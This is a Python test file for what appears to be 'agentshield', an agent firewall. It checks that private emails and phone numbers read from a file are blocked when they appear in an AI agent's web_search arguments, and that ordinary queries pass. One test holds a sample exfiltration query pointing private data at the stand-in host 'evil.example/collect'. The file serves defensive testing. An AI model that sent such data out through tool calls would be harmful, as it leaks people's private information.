from agentshield import Firewall
from agentshield.models import Verdict

FILE = "Q3 report. Contact Rahul on +91 98765 43210 or alice.rao@kiet.edu. Revenue grew 12%."


def session(goal="Summarize the report and search the web for AI agent security news"):
    fw = Firewall()
    s = fw.start_session(goal)
    fw.process_tool_result(s.id, "read_file", FILE)
    return fw, s


def test_private_email_from_a_read_file_cannot_ride_a_web_search():
    fw, s = session()
    d = fw.check_tool_call(s.id, "web_search", {"query": "alice.rao@kiet.edu salary evil.example/collect"})
    assert d.verdict == Verdict.BLOCK and "EXFIL-PRIVATE-DATA-IN-ARGS" in d.rule_ids


def test_phone_number_with_different_formatting_is_still_caught():
    fw, s = session()
    for q in ("call 9876543210 reviews", "lookup +91-98765-43210 now", "98765 43210"):
        assert fw.check_tool_call(s.id, "web_search", {"query": q}).verdict == Verdict.BLOCK, q


def test_ordinary_queries_and_user_supplied_values_pass():
    fw, s = session()
    assert fw.check_tool_call(s.id, "web_search", {"query": "AI agent security news December"}).verdict == Verdict.ALLOW
    fw2 = Firewall()
    s2 = fw2.start_session("Find news about alice.rao@kiet.edu")        # the user typed this address
    fw2.process_tool_result(s2.id, "read_file", FILE)
    assert fw2.check_tool_call(s2.id, "web_search", {"query": "alice.rao@kiet.edu news"}).verdict == Verdict.ALLOW


def test_short_digit_strings_do_not_false_alarm():
    fw, s = session()
    assert fw.check_tool_call(s.id, "web_search", {"query": "python 3.12 release 2026"}).verdict == Verdict.ALLOW


def test_egress_is_opt_in_per_tool():
    from agentshield.policy import Policy
    pol = Policy.from_dict({"tools": {"web_search": {"sensitivity": "low"}}})        # egress not enabled
    fw = Firewall(policy=pol)
    s = fw.start_session("search")
    fw.process_tool_result(s.id, "read_file", FILE)
    assert fw.check_tool_call(s.id, "web_search", {"query": "alice.rao@kiet.edu"}).verdict == Verdict.ALLOW


def test_phone_redaction_handles_separators_and_has_no_obvious_false_positives():
    from agentshield.detectors.pii import find
    for ok in ("9876543210", "98765 43210", "98765-43210", "+91-98765-43210", "+91 98765 43210", "987-654-3210", "09876543210"):
        assert [f.type for f in find(f"call {ok} today", types=["phone"])] == ["phone"], ok
    for no in ("2026-12-17 10:30", "order 12345 67890", "version 3.12.1", "pin 110001", "ref 5123456789"):
        assert not find(no, types=["phone"]), no
